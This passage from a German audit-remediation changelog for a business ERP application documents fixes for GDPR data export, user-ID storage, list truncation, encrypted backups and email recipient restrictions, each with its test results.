`frontend/src/components/sales/quote/form/QuotePositionForm.js`,
`frontend/src/components/sales/SalesQuoteDetailPage.js`,
`frontend/src/components/sales/OrderConfirmationDetailPage.js`,
`backend/tests/test_betrag_eine_quelle.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_betrag_eine_quelle.py` → **22 passed**.
Gegen den Stand **ohne** #17 scheitern **16** davon, und zwar mit den Zahlen
aus dem Befund: „Liste 1.428,00 gegen Zahlungsinformation 1.190,00"
(Klischee), „Liste 1.000,00 gegen 1.190,00" (steuerfrei), „nach der vollen
Zahlung stehen noch −10,00 offen", „gemahnt werden 1.190,00, auf dem Beleg
stehen 1.200,00", „190,00 EUR Steuer auf einem steuerfreien Angebot" und
dasselbe für Angebotsliste und AB. `npx craco build` meldet „Compiled
successfully", der `eslint.undefcheck` läuft ohne Fehler.

A/B über die ganze Suite (zwei Stände, zwei Wegwerf-Datenbanken): 189 gegen
186 fehlschlagende Test-IDs. Die drei Unterschiede sind keine Regressionen —
`test_split_off::test_los_ohne_herkunft…` läuft einzeln grün (Reihenfolge),
und die beiden PDF-Tests scheitern an der lokalen WeasyPrint-Installation:
`pango_context_set_round_glyph_positions` fehlt in der geladenen
`libpango-1.0-0.dll`. Nachgeprüft: **jedes** Angebots-PDF fällt damit auf
**beiden** Ständen mit demselben Fehler aus, auch auf dem unveränderten.

> **Das Rendern des PDF ist lokal nicht prüfbar.** Deshalb prüfen fünf Tests
> die Stufe davor: `generate_sales_quote_html`, `generate_order_confirmation_html`
> und `generate_purchase_order_html` werden direkt aufgerufen und der erzeugte
> Belegtext gelesen — mit steuerfreiem und mit inländischem Kunden, dazu ein
> englisches Angebot (dort steht das neutrale „VAT", nicht der deutsche
> Befreiungsgrund) und die Gegenprobe auf der Bestellung.

---

### Auskunft nach Art. 15 DSGVO (Audit-Befund #39) – 2026-09-09

**Problem.** Es gab keinen Weg, alle Daten einer Person auszugeben. Vorhanden
waren nur Teilansichten je Kunde (Umsatz, Produkte, Belegzeitachse) und die
DATEV-Debitorenliste. Ein Auskunftsbegehren war damit Handarbeit über rund
25 Sammlungen — und wer dabei eine vergisst, hat die Auskunft nicht erteilt,
sondern nur so ausgesehen.

**Fix.** `routes/helpers/auskunft.py` führt die Fundstellen einer Person
**als Daten**, nicht als Code an vier Stellen:

```python
Fundstelle("packing_items",
           ("customer_id", "origin_customer_id", "planned_customer_id"),
           "Kommissionierung und Lagerbestand")
```

Vier Endpunkte hängen daran, alle mit `Content-Disposition: attachment`:

| Endpunkt | Wer darf |
|---|---|
| `GET /customers/{id}/export` | Admin |
| `GET /suppliers/{id}/export` | Admin |
| `GET /commission-partners/{id}/export` | Admin |
| `GET /users/{id}/export` | Admin **oder die Person selbst** |

> **Der Befund nennt nur Kunde und Mitarbeiter.** Das System führt aber vier
> Personengruppen: Lieferanten sind im Zweifel selbst natürliche Personen und
> ihre `contacts[]` sind es immer, und ein Provisionspartner steht mit Name,
> Anschrift, USt-ID, E-Mail und Telefon im Stamm. Eine Auskunftsfunktion, die
> zwei von vier auslässt, ist keine.

> **Nur Administratoren, obwohl der Modul-Wächter (§5.8) einen GET schon bei
> `can_view_master_data` durchließe.** Ein vollständiges Dossier auf einen
> Klick ist etwas anderes als die Kundenmaske: es bündelt, was sonst über ein
> Dutzend Ansichten verteilt ist. Die Selbstauskunft eines Mitarbeiters ist
> die Ausnahme — Art. 15 ist *sein* Recht.

**Drei Dinge, die eine Auskunft kaputtmachen, und was dagegen steht:**

1. **Eine vergessene Sammlung.** `test_auskunft.py` geht alle `db.<name>.`
   im Code durch und verlangt, dass jede entweder in einer
   Fundstellen-Tabelle oder in `OHNE_PERSONENBEZUG` steht. Der Test hat
   dabei sofort zwei gefunden: `packing_lists` (wird nur noch gelesen, steht
   jetzt in der Kundentabelle — Altbestand ist auch Bestand) und `settings`
   (nur lesend für den Briefkopf, keine fremde Person).
2. **Ein Blob mittendrin.** `customer_files.file_data` ließe sich per
   Projektion ausschließen — Base64 kann aber auch tief in
   `items[].attachments[].file_data` eines Altbelegs liegen, den
   `adopt_inline_attachments` noch nicht umgeschrieben hat. Deshalb räumt
   `ohne_blobs` rekursiv auf jeder Tiefe auf, Passwort-Hashes inklusive.
3. **Die Auskunft geht raus — und nimmt mit, was anderen gehört.** Zum
   Auftrag eines Kunden gehört eine Einkaufsanfrage, und die trägt
   Lieferant und Einkaufspreis. Wer die Datei ungeprüft weiterreicht, legte
   offen, bei wem er kauft und was er verdient. `INTERN_IM_KUNDENEXPORT`
   nimmt das heraus, `INTERN_IM_LIEFERANTENEXPORT` spiegelbildlich den
   Endkunden und die Verkaufspreise. Das Feld bleibt mit einem Hinweis
   stehen, statt spurlos zu verschwinden — Art. 15 Abs. 4 nimmt die Rechte
   anderer ausdrücklich aus, und das darf man sehen.

> **Die Mitarbeiterauskunft gibt nur Belegköpfe** (`NUR_BELEGKOPF`). Die
> Angabe über die Person ist „hat Beleg X am Tag Y angelegt", nicht der
> Inhalt des Belegs. Sonst händigte die Selbstauskunft eines Mitarbeiters die
> halbe Geschäftsdatenbank aus, samt Kundennamen und Preisen.

**Was die Auskunft über die Daten hinaus enthält.** Art. 15 verlangt auch
Zwecke, Empfänger und Speicherdauer. Der Abschnitt `hinweise` nennt Resend
(Belegversand), Make.com (Transport- und Preiskalkulation) und die
Steuerberatung (DATEV) mit dem, was jeweils übermittelt wird, dazu die
Aufbewahrung der Belege — **gekennzeichnet als Beschreibung dessen, was die
Anwendung tut**. Die rechtliche Einordnung nimmt der Betreiber vor; eine
Anwendung kann sie nicht treffen, und so zu tun wäre schlimmer als die Lücke
zu benennen.

**Was die Auskunft nicht finden kann** — und selbst ausweist
(`hinweise.nicht_erfasst`): einen Namen in einem Freitextfeld (Notizen,
Bemerkungen, Belegtexte); danach lässt sich nicht zuverlässig suchen. Ebenso
den Inhalt hinterlegter Dateien (die Auskunft benennt sie mit Name, Größe und
Datum) und die Versandprotokolle des E-Mail-Dienstleisters. Läuft eine
Fundstelle auf `MAX_TREFFER`, steht das als `unvollstaendig` in der Datei —
eine gekappte Auskunft, die sich für vollständig ausgibt, wäre schlimmer als
gar keine.

**Berührungspunkt mit #35.** Ein Teil der Anwendung legt an
`created_by`/`updated_by`/`uploaded_by` die **E-Mail-Adresse** statt der ID ab
(`purchase.py`, Eingangsrechnung, Musterlager). Die Mitarbeiterauskunft sucht
deshalb über beides; eine Suche nur nach der ID fände die Hälfte nicht. Wird
#35 umgesetzt, kann die E-Mail aus `gesucht_nach` verschwinden.

**Oberfläche.** `shared/AuskunftButton.jsx` an einer Stelle, eingebunden auf
der Kunden- und Lieferantendetailseite, in der Mitarbeiterliste
(Einstellungen → Mitarbeiter) und als „Meine Daten herunterladen" auf der
Profilseite. Der Download läuft über `downloadViaServerUrl` und damit über
ein an den Pfad gebundenes Kurzzeit-Token (§7, AUDIT.md #9) — das trägt die
Nutzer-ID, die Rechteprüfung im Endpunkt gilt also weiter. Ein Test weist das
nach: ein Mitarbeiter mit `can_view_master_data` bekommt über den
Download-Weg denselben 403 wie über die API.

**Betroffene Dateien:** `backend/routes/helpers/auskunft.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/customers.py`,
`backend/routes/suppliers.py`, `backend/routes/auth.py`,
`backend/routes/invoices.py`,
`frontend/src/components/shared/AuskunftButton.jsx` (neu),
`frontend/src/components/CustomerDetailPage.js`,
`frontend/src/components/SupplierDetailPage.js`,
`frontend/src/components/settings/EmployeesPage.js`,
`frontend/src/components/settings/ProfilePage.js`,
`backend/tests/test_auskunft.py` (neu), `AUDIT.md`, `CLAUDE.md`.

**Verifikation.** `pytest tests/test_auskunft.py` → **24 passed**, nichts
übersprungen (auch der Rechte-Test läuft mit einem echten eingeschränkten
Konto). Gegen den Stand **ohne** #39 antworten alle vier Endpunkte mit 404.
Der Sucher fand beim ersten Lauf zwei nicht zugeordnete Sammlungen. `npx
craco build` meldet „Compiled successfully", `eslint.undefcheck` läuft ohne
Fehler.

---

### Am Beleg steht die Nutzer-ID (Audit-Befund #35) – 2026-09-09

**Problem.** An Belegen, Historien und Bewegungen stand die **E-Mail-Adresse**
des Mitarbeiters statt seiner ID: in `audit_log[].user_email`, an
`created_by`/`updated_by` der Bestellung, an der Eingangsrechnung
(`uploaded_by`), an der automatischen Rechnung aus dem Warenausgang, im
Statusverlauf der Fracht (`changed_by`), an Musterbewegungen
(`created_by_email`) und im Freitext der Lager-Historie („abgespalten durch
max.mustermann@firma.de").

Gebraucht wird davon nur, **wer** es war — dafür genügt die ID. Die Adresse ist
zugleich Anmeldekennung und Kontaktkanal und lag damit verstreut über ein
Dutzend Sammlungen: jede einzelne müsste ein Löschbegehren (#18) anfassen, und
die Auskunft (#39) muss bis heute nach ID **und** Adresse suchen.

Dazu kam ein stiller Fehler: zwei Stellen schrieben
`getattr(current_user, "full_name", None) or current_user.email`. Die Property
gab es am Modell **nicht** — das `getattr` lieferte immer `None`, und damit
landete überall die Adresse. Genau das, was der Ausdruck vermeiden wollte.

**Fix.** Drei Regeln, eine Stelle (`routes/helpers/nutzer.py`):

| | |
|---|---|
| gespeichert wird | `current_user.id` |
| angezeigt wird | der Name, aufgelöst beim Lesen (`mit_namen`) |
| im **Freitext** steht | der Name (`nutzer_label`) |

> **Warum im Freitext der Name und nicht die ID.** „abgespalten durch
> 3f8c1e2a-…" hilft niemandem. Der Satz wird gelesen, nicht gejoint. Der Name
> ist die kleinste Angabe, die den Zweck erfüllt — die Adresse ist mehr, die
> UUID ist weniger.

`User.full_name` gibt es jetzt wirklich; sie fällt nur dann auf die Adresse
zurück, wenn überhaupt kein Name gepflegt ist (ein leeres Feld wäre in einer
Historie schlimmer als eine Adresse).

**Die Anreicherung ist additiv.** `mit_namen` legt `created_by_name` neben
`created_by` und fasst das Originalfeld nicht an — die Feldnamen sind Vertrag,
und mehrere Übersichten filtern und sortieren bereits über `created_by`
(§5.1a). Ein Datenbankzugriff für alle Belege, nicht einer je Beleg. Eingebettete
Verläufe (`audit_log`, `outgoing_status_history`) stehen als Liste in
`VERLAEUFE`; ihr Zielfeld ist ausdrücklich angegeben, weil aus `user_id`
`user_name` werden muss und nicht `user_id_name` — und genau `user_name` liest
`shared/AuditLogCard.js`.

> **Altbestand bleibt lesbar.** `anzeigename` gibt einen Wert, den es nicht als
> ID gibt, unverändert zurück. Eine alte Zeile zeigt also weiter die Adresse,
> statt zu einem Strich zu werden. Aufräumen (idempotent):
> `python -m backend.scripts.migrate_nutzer_ids`. Das Skript lässt **unbekannte
> Adressen stehen** — ein Mitarbeiter, den es nicht mehr gibt, lässt sich nicht
> auflösen, und seine Adresse zu löschen vernichtete die Angabe „wer war das"
> ersatzlos. Es listet sie auf; die Entscheidung liegt beim Betreiber.

**Im Browser** liegt nur noch, was die Oberfläche braucht:
`frontend/src/utils/sessionUser.js` reduziert auf `id`, `role`, `first_name`,
`last_name`, `permissions`. Das läuft **auch beim Start** über den bereits
gespeicherten Wert — sonst behielte jede laufende Sitzung bis zur nächsten
Anmeldung die alte, vollständige Kopie. Der Avatar zeigt jetzt Initialen aus
dem Namen statt des ersten Buchstabens der Adresse („AM" statt „a"), die
Sidebar den Namen. Die Profilseite holt die Adresse per `GET /users/{id}` —
sie ist die Anmeldekennung, dort gehört sie hin.

**`customers.sales_representative`** bleibt, wie es ist: das ist mit #48
geprüft und bewusst nicht entfernt worden (Feld wird in der Kundenmaske
gepflegt und angezeigt).

**Ein bestehender Test hat das alte Verhalten festgeschrieben.**
`test_return_to_packlist.py` verlangte `"admin@test.de" in notes`. Das ist
genau die Zeile, die jetzt „durch Immer" lautet. Der Test prüft nun, dass
überhaupt jemand genannt wird **und** dass hinter „durch" kein `@` steht — er
ist damit strenger als vorher.

**Betroffene Dateien:** `backend/routes/helpers/nutzer.py` (neu),
`backend/routes/helpers/audit.py`, `backend/routes/helpers/__init__.py`,
`backend/models/user.py`, `backend/models/sample.py`,
`backend/models/logistics.py`, `backend/routes/purchase.py`,
`backend/routes/sales.py`, `backend/routes/invoices.py`,
`backend/routes/warehouse.py`, `backend/routes/logistics.py`,
`backend/routes/samples.py`, `backend/routes/stock_articles.py`,
`backend/routes/customer_files.py`, `backend/services/sample_service.py`,
`backend/scripts/migrate_nutzer_ids.py` (neu),
`frontend/src/utils/sessionUser.js` (neu), `frontend/src/App.js`,
`frontend/src/components/Header.js`, `frontend/src/components/Sidebar.js`,
`frontend/src/components/settings/ProfilePage.js`,
`frontend/src/components/shared/AuditLogCard.js`,
`frontend/src/components/accounting/IncomingInvoicesTab.js`,
`frontend/src/components/warehouse/WarenAusgangTab.js`,
`backend/tests/test_nutzer_id_statt_adresse.py` (neu),
`backend/tests/test_return_to_packlist.py`, `AUDIT.md`, `CLAUDE.md`.

**Verifikation.** `pytest tests/test_nutzer_id_statt_adresse.py` →
**18 passed**, nichts übersprungen. Ein Sucher hält fest, dass
`current_user.email` außerhalb von `auth.py` nirgends mehr in ein Dokument
geht. Das Migrationsskript wird auf einem künstlichen Altbestand ausgeführt
(beide Wegwerf-Datenbanken hatten an den betroffenen Feldern gar keine
Adressen mehr — die Schreibpfade waren in den Testdaten nie gelaufen), inkl.
zweitem Lauf mit „nichts zu tun" und dem Fall der nicht auflösbaren Adresse.

Im Browser gegen das gebaute Bundle geprüft: Anmeldung, Dashboard, Sidebar
(„Immer / Admin" statt der Adresse), Profilseite (E-Mail vom Server geladen),
`localStorage.user` enthält genau `id`, `role`, `first_name`, `last_name`,
`permissions` — keine Adresse, kein `created_at`. Keine Konsolenfehler.
`npx craco build` meldet „Compiled successfully".

---

### Gekappte Übersichten (Audit-Befund #41) – 2026-09-09

**Problem.** Dreizehn Belegübersichten lasen mit `to_list(1000)` bzw.
`to_list(5000)` — ohne Seitenzahl, ohne Hinweis. Bei rund 1.000 Belegen im
Jahr verschwinden damit die **ältesten** wortlos: die Rechnungen von 2025 sind
irgendwann nicht mehr da, und die Suche in der Tabelle findet sie nicht, weil
sie gar nicht geladen sind.

Dahinter steckten aber zwei verschiedene Fehler, und sie brauchen zwei
verschiedene Antworten:

| | Beispiel | Antwort |
|---|---|---|
| **Übersicht** — man blättert darin | Rechnungen, Angebote, ABs | Seitenzahl + Hinweis + Filter |
| **Summe / Arbeitsliste** — es gibt keine zweite Seite | Kundenguthaben, Mahnwesen, Produktionsplan | **vollständig lesen** |

**Fix, Teil 1: die Übersichten.** `routes/helpers/listen.py` verallgemeinert,
was #20 für Kunden und Produkte eingeführt hat: `?skip=`/`?limit=` (gedeckelt),
`X-Total-Count` und `X-Truncated`, dazu `?q=` und `?jahr=`. Der
Response-Interceptor des Frontends macht aus `X-Truncated` schon seit #20
einen Hinweis — der greift jetzt für alle dreizehn.

> **Der Jahresfilter läuft über die Belegnummer, nicht über ein Datum.**
> `created_at` liegt je nach Erzeuger als ISO-Zeichenkette oder als BSON-Date
> vor (§5.5a) — MongoDB vergleicht erst nach BSON-Typ, ein `$gte`/`$lt` darauf
> liefert also stillschweigend das Falsche. Die Nummer trägt das Jahr ohnehin
> in der Mitte (`ANG-2026-00001`, §5.3) und ist immer eine Zeichenkette. `jahr`
> geht durch `int()`, sonst wäre der Parameter ein Regex-Fragment in einer
> Query (dieselbe Falle wie #26/#27).

> **`uebersicht_filter` verbindet mit `$and`, nicht per `dict`-Update.**
> `such_filter` bringt ein `$or` mit, und ein aufrufereigener Filter kann ein
> zweites mitbringen — ein flaches Update verlöre eines davon stillschweigend.

**Fix, Teil 2: was nicht gekappt werden darf.** `alle_dokumente` liest
vollständig und bricht oberhalb von `MAX_VOLLSTAENDIG` mit einem Fehler ab,
statt eine zu kleine Zahl auszuliefern. Betroffen waren:

* **Kundenguthaben** — summierte die ersten 1.000 offenen Gutschriften; ab der
  1.001. war das Guthaben des Kunden schlicht zu niedrig.
* **Mahn-Zusammenfassung** und die **Liste der überfälligen Rechnungen** — wer
  dort gekappt wird, wird nie gemahnt.
* **Provisionsabrechnung** — sie wird ausgezahlt.
* **Produktionsplan**, **Wareneingang**, **Warenausgang** — Arbeitslisten. Was
  dort fehlt, wird nicht produziert, nicht eingebucht, nicht abgeholt. Diese
  drei hat erst der Sucher im Test gefunden; im Befund stehen sie nicht.
* **Gedruckte Pickliste** — der fehlende Rest schickt jemanden mit halber Ware
  los.
* **Belegzeitachse** des Kunden — sie zählt am Ende („12 Belege").

**Oberfläche.** `shared/JahrFilter.jsx` an einer Stelle, eingebunden in
Rechnungen, Angebote, Auftragsbestätigungen und Bestellungen. Der Filter geht
an den **Server** — ein Jahresfilter, der nur die geladene Liste durchsucht,
hilft genau dort nicht, wo er gebraucht wird. Die Jahresliste ist bewusst
nicht aus den geladenen Belegen abgeleitet: genau die fehlenden Jahre stünden
dann nicht zur Wahl.

**Was offen bleibt.** Die Seiten laden weiterhin eine Seite (2.000 Belege) und
filtern den Rest im Browser; sie blättern nicht. Bis 2.000 Belegen je Art ist
das richtig und schnell, darüber sagt die Anwendung Bescheid und der
Jahresfilter führt zum Ziel. Echtes Blättern mit serverseitiger Sortierung
wäre der nächste Schritt — er gehört zur UI-Arbeit, nicht zu diesem Befund.
Neun der dreizehn Übersichten haben noch keinen Jahresfilter in der
Oberfläche; ihre Parameter gibt es, die Knöpfe fehlen. Betroffen sind
Arbeitslisten (Pickliste, Fracht, Lieferschein), die sich mit der Abarbeitung
leeren, und Listen ohne eigenen Nummernkreis.

**Betroffene Dateien:** `backend/routes/helpers/listen.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/sales.py`,
`backend/routes/purchase.py`, `backend/routes/invoices.py`,
`backend/routes/logistics.py`, `backend/routes/warehouse.py`,
`backend/routes/customers.py`, `backend/routes/articles.py`,
`frontend/src/components/shared/JahrFilter.jsx` (neu),
`frontend/src/components/accounting/OutgoingInvoicesTab.js`,
`frontend/src/components/sales/SalesQuotesPage.js`,
`frontend/src/components/sales/OrderConfirmationsPage.js`,
`frontend/src/components/purchase/PurchaseOrdersPage.js`,
`backend/tests/test_uebersichten_kappung.py` (neu), `AUDIT.md`, `CLAUDE.md`.

**Verifikation.** `pytest tests/test_uebersichten_kappung.py` → **68 passed**,
nichts übersprungen (eine Fixture legt in den drei Sammlungen, die in einer
Testdatenbank leer bleiben, je zwei Datensätze an — sonst wären genau diese
Endpunkte ungetestet). Gegen den Stand **ohne** #41 lässt sich das direkt
gegenüberstellen: dort liefert `?limit=1` bei den Rechnungen **112** Einträge
und keine einzige Kopfzeile, hier **1** Eintrag mit `X-Total-Count` und
`X-Truncated`. Ein Sucher hält fest, dass keine Belegsammlung mehr an einer
festen Zahl hängt — er hat die drei Arbeitslisten gefunden, die im Befund
fehlen. `npx craco build` meldet „Compiled successfully".

---

### Sicherung von Datenbank und Uploads (Audit-Befund #37) – 2026-09-09

**Problem.** „Backup" war ein von Hand getipptes `mongodump --gzip` ins
Home-Verzeichnis: unverschlüsselt, ohne Rotation, ohne Kopie außerhalb des
Servers — und **ohne die Uploads**. Die Eingangsrechnungen und die
Frachtdokumente liegen in eigenen Volumes (`incoming_invoices`,
`freight_docs`); ein Dump der Datenbank allein hätte nach einem Ausfall Belege
wiederhergestellt, deren Dateien fehlen. Die Anleitung markierte das selbst
als offen.

**Fix.** `deploy/backup.sh` macht daraus einen Vorgang: Datenbank, beide
Volumes, Manifest, GnuPG/AES-256, **Gegenlesen**, Off-Site-Kopie, Rotation.
Dazu `deploy/restore.sh`, `deploy/wawi-backup.service` und `.timer`.

> **Schritt 5 ist kein Beiwerk.** Jede frisch geschriebene Sicherung wird
> sofort wieder entschlüsselt und ihr Inhalt geprüft. Ohne das fällt eine
> kaputte Passphrase, ein volles Dateisystem oder ein abgebrochenes `gpg` erst
> am Tag des Ausfalls auf.

> **Aufgeräumt wird zuletzt.** Andersherum räumte ein Lauf die alten
> Sicherungen weg und scheiterte danach an der neuen — und man hätte gar keine
> mehr.

> **Die Passphrase steht nicht in `server.env`.** Dort steht auch das
> Datenbankpasswort; wer beides hat, hat Sicherung und Schlüssel in einem
> Griff. Sie liegt in `/etc/wawi/backup.passphrase` mit Modus 600, und das
> Skript weigert sich zu laufen, wenn die Rechte weiter sind.

**Wiederherstellung mit drei Gängen.** Ohne einen davon tut `restore.sh`
nichts — ein Wiederherstellen aus Versehen wäre schlimmer als gar keines:

| | |
|---|---|
| `--anschauen` | zeigt nur das Manifest |
| `--probe` | spielt die Datenbank als `business_central_probe` ein, fasst Uploads und Echtbestand nicht an |
| `--ernstfall` | Datenbank **und** Uploads, nach Eingabe von `JA, WIEDERHERSTELLEN`, mit angehaltenem Backend |

**Zwei Dinge hat erst die Generalprobe gefunden:**

1. **Das Bind-Mount für das Zwischenergebnis.** Die erste Fassung schrieb die
   Volume-Archive über `-v "$ARBEIT":/ziel` — ein Pfad, den der Docker-Daemon
   sehen muss. Auf dem Server trifft das zu, aber es machte den Ablauf
   unprüfbar, sobald man ihn woanders nachstellt. Jetzt kommt das Archiv über
   **stdout** herein bzw. über **stdin** zurück; ein Mount weniger ist ohnehin
   richtig.
2. **`server.env` wurde ausgeführt statt gelesen.** `set -a; . "$UMGEBUNG"`
   machte aus einer Env-Datei Shell-Code: `BACKUP_VOLUMES=a b` ließ `b` als
   Befehl laufen. In dieser Datei stehen Zugangsdaten — sie gehört gelesen.
   Beide Skripte parsen jetzt `KEY=VALUE`, und die Volume-Liste ist
   kommagetrennt wie `CORS_ORIGINS`.

**`.gitattributes`** (neu): der Entwicklungsrechner steht auf
`core.autocrlf=true`. Ohne die Regel bekäme `backup.sh` CRLF und der Server
antwortete mit `/usr/bin/env: 'bash\r': No such file or directory` — nachts um
03:20 im Journal, wo niemand hinsieht.

**Was beim Betreiber offen bleibt** — und was keine Software erledigen kann:

- `BACKUP_REMOTE` auf ein echtes Ziel setzen (z. B. Hetzner Storage Box). Ohne
  das liegt die Sicherung neben dem Original und übersteht genau die Ausfälle,
  die das Original auch überstanden hätte. Das Skript warnt bei jedem Lauf.
- Die Passphrase an einem zweiten Ort verwahren. Ohne sie ist jede Sicherung
  wertloses Rauschen, auch für den Betreiber.
- Den Probelauf einmal im Quartal wirklich machen, an einem ruhigen Vormittag.

**Betroffene Dateien:** `deploy/backup.sh` (neu), `deploy/restore.sh` (neu),
`deploy/wawi-backup.service` (neu), `deploy/wawi-backup.timer` (neu),
`deploy/server.env.example`, `deploy/README-Server.md` (neuer Abschnitt 10),
`.gitattributes` (neu), `backend/tests/test_sicherung.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_sicherung.py` → **36 passed**. Die Tests
prüfen, was sich am Skript festmachen lässt: Syntax (`bash -n`),
Ausführbar-Bit **im Git-Index** (NTFS kennt keines), LF-Zeilenenden,
Abdeckung beider Volumes, Verschlüsselung, Gegenlesen, Reihenfolge von
Kopie und Rotation, und dass die Wiederherstellung ohne Schalter nichts tut.

Der **vollständige Durchlauf** ist einmal von Hand gelaufen — in einem
Linux-Container mit Zugriff auf den Docker-Daemon, gegen die Wegwerf-Datenbank
`wawi_audit_test` und zwei Wegwerf-Volumes:

| Schritt | Ergebnis |
|---|---|
| Sicherung | 284 KB, kein Klartext in der Datei |
| Gegenlesen | Manifest, Datenbank und beide Volumes gefunden |
| falsche Passphrase | Zugriff verweigert |
| ohne Schalter | `restore.sh` tut nichts |
| Probe-Wiederherstellung | 36 Sammlungen, 2.224 Dokumente |
| Zahlenvergleich | 625 Rechnungen im Original, **625** in der Probe |
| Volume-Inhalt | Datei kam wortgleich zurück |

Danach Probe-Datenbank und Wegwerf-Volumes wieder entfernt; `business_central`
war zu keinem Zeitpunkt beteiligt.

---

### Empfänger und Versandprotokoll (Audit-Befund #7, zweite Hälfte) – 2026-09-10

**Problem.** Der *Inhalt* einer Mail war seit dem 2026-09-09 gebändigt — der
**Empfänger** nicht. Er kam als freier Text aus dem Request. Damit ging ein
echtes Angebot mit Preisen, Adressen und Ansprechpartnern an jede Adresse der
Welt, abgeschickt mit Absender und Briefkopf der Firma. Und es blieb nichts
davon übrig: versendete Mails standen **nirgends** im System, die einzige
Kopie lag bei Resend. Die Frage „wo ist dieses Angebot hingegangen?" war nicht
zu beantworten.

Nach dem Escaping des Freitextes ist das kein Phishing-Problem mehr — die Mail
kann keine fremden Links und kein fremdes Layout tragen. Es ist ein
**Vertraulichkeitsproblem**: ein vollständiger Beleg an einen Empfänger, der
ihn nichts angeht.

**Entscheidung.** Zwei Wege standen zur Wahl und wurden beide genommen:

- **C — die Adresse muss zum Beleg gehören.** Erlaubt sind die hinterlegten
  Adressen des Kunden bzw. Lieferanten *dieses* Belegs (Stammfelder **und**
  Ansprechpartner), weitere Adressen auf **derselben Domain**, Mitarbeiter und
  die Firma selbst.
- **D — jeder gelungene Versand steht am Beleg** (`sent_emails`).

**Warum die Domain und keine harte Positivliste.** „Schicken Sie das bitte auch
an meinen Kollegen in der Disposition" ist der Alltag. Eine harte Liste machte
daraus einen Anruf beim Vertrieb und einen neuen Stammdatensatz. Sicherheit,
die den Arbeitstag anhält, wird nach zwei Wochen umgangen — dann geht der Beleg
über das private Mailprogramm raus, und dort sieht ihn niemand mehr.

**Fix.** Neu `routes/helpers/versand.py`:

| Helfer | Aufgabe |
|---|---|
| `erlaubte_adressen` | Adressen und Domains eines Belegs, plus Mitarbeiter/Firma |
| `herkunft_von` | Einstufung ohne Datenbank: `stamm` / `domain` / `intern` / `frei` |
| `pruefe_empfaenger` | 403 für einen Mitarbeiter bei `frei`; Admins dürfen darüber hinaus |
| `protokolliere` | ein Eintrag in `sent_emails` — **nach** `assert_mail_versendet` |
| `protokoll` | das Protokoll eines Belegs, neueste Mail zuerst |

Angewandt auf alle sechs Versender: Angebot, Auftragsbestätigung, Rechnung,
Einkaufsanfrage, Bestellung und die Abweichungs-Mail des Wareneingangs.

**Vier Entscheidungen, die man leicht übersieht:**

- **Freemail-Domains öffnen die Nachbarschaft nicht.** Ein Kunde mit einer
  `@gmail.com`-Adresse ist im Handel normal. Zählte seine Domain, wäre jede
  Privatadresse der Welt wieder erlaubt — die Regel hätte sich selbst
  aufgehoben. Als **exakte** Stammadresse bleibt sie gültig. Die Liste enthält
  auch `qq.com` und `163.com`: die Lieferanten dieses Hauses sitzen in
  Ostasien.
- **Die Einkaufsanfrage kennt alle Lieferanten** (`alle_lieferanten=True`). Ihr
  Versand-Dialog bietet sie bewusst alle an, nicht nur die der Anfrage
  (CLAUDE.md §5.9) — eine Nachproduktion geht regelmäßig an ein zweites Haus.
  Das hier einzuschränken hieße, eine dokumentierte Arbeitsweise zu brechen.
  Ausgeschlossen bleibt trotzdem alles, was gar kein Geschäftspartner ist. Beim
  **Angebot** gilt das nicht: dort bleibt es beim Kunden des Belegs.
- **Administratoren dürfen darüber hinaus.** Nicht aus Bequemlichkeit — den
  Fall gibt es (Steuerberater, Spediteur, Handelsvertreter des Kunden), und der
  einzige andere Ausweg wäre, für jeden Einzelfall einen Ansprechpartner in die
  Stammdaten zu erfinden. Damit verdürbe man genau die Daten, auf denen die
  Regel steht. Der Versand steht dann als `frei` im Protokoll und ist
  auffindbar.
- **Die Abweichungs-Mail geht nur an den Kunden.** Der Dialog belegt das Feld
  mit `customer_email` vor (CLAUDE.md §5.5); der Lieferant steht deshalb nicht
  in der Positivliste. Was er von einer Unterlieferung erfährt, entscheidet der
  Einkauf über die Bestellung.

**Warum eine eigene Sammlung und kein Feld am Beleg.** Ein Protokoll im Beleg
verschwindet mit ihm und lässt sich nicht quer abfragen — „welche Belege gingen
im letzten Quartal an eine fremde Domain?" ist die Frage, die man im Ernstfall
stellt. `sent_emails` steht deshalb auch in der Auskunft (§5.12): in der
Kunden- und Lieferantenauskunft über `customer_id`/`supplier_id`, in der
Mitarbeiterauskunft über `sent_by` — dort aber **ohne** `recipient`. „Hat Beleg
X am Tag Y verschickt" ist die Angabe über den Mitarbeiter; **wer** ihn bekommen
hat, gehört in dessen eigene Auskunft (Art. 15 Abs. 4).

Aus demselben Grund tragen die Einträge der **Einkaufsseite** keinen
`customer_id`: sonst stünde die Lieferantenadresse in der Kundenauskunft —
genau die Bezugsquelle, die `INTERN_IM_KUNDENEXPORT` sonst herausnimmt.

**Frontend.** `shared/Versandprotokoll.jsx` — eine aufklappbare Karte, die erst
erscheint, wenn etwas verschickt wurde. Eingebunden auf der Detailseite von
Angebot, Auftragsbestätigung, Bestellung und Einkaufsanfrage; die Rechnung hat
keine Detailseite, dort steht sie im Versand-Dialog, und das ist ohnehin die
Stelle, an der die Frage aufkommt: ist die schon raus? Markiert wird nur, was
vom Normalfall abweicht — „gleiche Domain", „intern", „fremde Adresse".

**Bewusst nicht gespiegelt:** die Regel läuft nur serverseitig. Eine
Vorprüfung im Browser wäre eine sechste Spiegelung (CLAUDE.md §7) und liefe
irgendwann auseinander; stattdessen sagt die Absage im Klartext, wie es doch
geht — Ansprechpartner hinterlegen oder von einem Administrator senden lassen.

**Betroffene Dateien:** `backend/routes/helpers/versand.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/helpers/nutzer.py`
(`sent_by` in `NUTZER_FELDER`), `backend/routes/helpers/auskunft.py`,
`backend/routes/sales.py`, `backend/routes/purchase.py`,
`backend/routes/invoices.py`, `backend/routes/warehouse.py`,
`backend/server.py` (Indizes), `frontend/src/components/shared/Versandprotokoll.jsx`
(neu), `SalesQuoteDetailPage.js`, `OrderConfirmationDetailPage.js`,
`PurchaseOrderDetailPage.js`, `PurchaseInquiryDetailPage.js`,
`accounting/modals/EmailModal.js`, `accounting/OutgoingInvoicesTab.js`,
`backend/tests/test_versandprotokoll.py` (neu), `AUDIT.md`, `CLAUDE.md`.

**Verifikation.** `pytest tests/test_versandprotokoll.py` → **41 passed**.
**Kein `send-email` wird dabei aufgerufen** — Resend verschickt mit gültigem Key
